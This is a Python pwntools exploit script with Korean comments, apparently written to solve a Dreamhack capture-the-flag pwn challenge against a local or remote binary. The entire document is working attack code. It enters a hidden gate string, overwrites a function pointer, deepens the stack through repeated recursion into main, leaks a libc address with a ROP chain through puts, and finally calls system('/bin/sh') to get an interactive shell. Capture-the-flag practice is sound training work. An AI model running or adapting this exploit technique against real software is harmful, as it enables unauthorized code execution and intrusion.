from pwn import *

context.arch = "amd64"
context.log_level = "info"

e = ELF("./deploy/prob")
libc = ELF("./deploy/libc.so.6")

if args.REMOTE:
    HOST, PORT = "host3.dreamhack.games", 12345  # TODO: 문제 페이지의 실제 호스트/포트로 교체
    p = remote(HOST, PORT)
else:
    p = process(e.path)

pop_rdi = 0x40129B   # pop rdi ; nop ; pop rbp ; ret
ret_gadget = 0x40101A
OFFSET = 40          # buffer(32) + saved rbp(8)
DEPTH = 1100         # 최소 ~1010, 여유를 둔 값

# --- 0단계: 숨은 게이트 ---------------------------------------------------
# read_input(s1, 16)은 정확히 16바이트를 요구한다
p.send(b"Decision2Solve" + b"\x00" * 2)

# --- 1단계: 임의 쓰기 1회 ---------------------------------------------------
# safe 포인터(0x404010)만 main으로 덮는다.
# unsafe 포인터(0x404018)는 그대로 둬서 메뉴 2번이 계속 진짜 unsafe_func로 가게 한다.
p.send(p64(0x404010))            # 주소: 8바이트
p.send(p64(e.sym["main"])[:6])   # 값: 6바이트 (상위 2바이트는 안 보냄)

# --- 2단계: 스택을 깊게 만든다 -----------------------------------------------
# main() 재귀 한 번당 소모량 = sub rsp,0x30(48) + call의 리턴주소(8) + push rbp(8) = 0x40
# unsafe_func가 0x10000바이트를 다 받고도 스택 끝을 넘지 않으려면
# 버퍼 위쪽 여유 공간이 0x10000바이트보다 커야 한다.
# 방금 임의 쓰기를 마친 "원래 main"은 이미 게이트를 지나 메뉴 프롬프트 상태다.
# 여기서 1을 골라야 재귀(= main 재호출)가 시작된다.
p.sendafter(b"> ", b"1\n")

for _ in range(DEPTH - 1):
    p.sendafter(b"> ", b"B" * 16)   # 재귀로 새로 시작된 main()의 게이트 입력
    p.sendafter(b"> ", b"1\n")      # 그 main()의 메뉴 -> 다시 1 (더 깊은 재귀)

# --- 3단계: 가장 깊은 main()에서 이번엔 2를 골라 진짜 unsafe_func 호출 ----------
p.sendafter(b"> ", b"B" * 16)
p.sendafter(b"> ", b"2\n")

rop  = b"A" * OFFSET
rop += p64(pop_rdi) + p64(e.got["puts"]) + p64(0)   # p64(0)은 pop rbp 몫
rop += p64(e.plt["puts"])
rop += p64(ret_gadget)        # system 호출 전 스택 정렬용으로도 재사용 가능
rop += p64(e.sym["main"])     # 복귀해서 2라운드 준비
p.send(rop.ljust(0x10000, b"A"))

leak = u64(p.recvline().strip().ljust(8, b"\x00"))
libc.address = leak - libc.sym["puts"]
log.success(f"puts leak = {hex(leak)}")
log.success(f"libc base = {hex(libc.address)}")

# --- 4단계: system("/bin/sh") -------------------------------------------
# main 맨 앞으로 돌아왔으므로 16바이트 게이트 입력이 다시 필요하다.
# 이미 깊은 스택 구간 안이라 추가 재귀는 필요 없다.
p.sendafter(b"> ", b"B" * 16)
p.sendafter(b"> ", b"2\n")

binsh = next(libc.search(b"/bin/sh"))
rop2  = b"A" * OFFSET
rop2 += p64(pop_rdi) + p64(binsh) + p64(0)
rop2 += p64(libc.sym["system"])
p.send(rop2.ljust(0x10000, b"A"))

p.interactive()
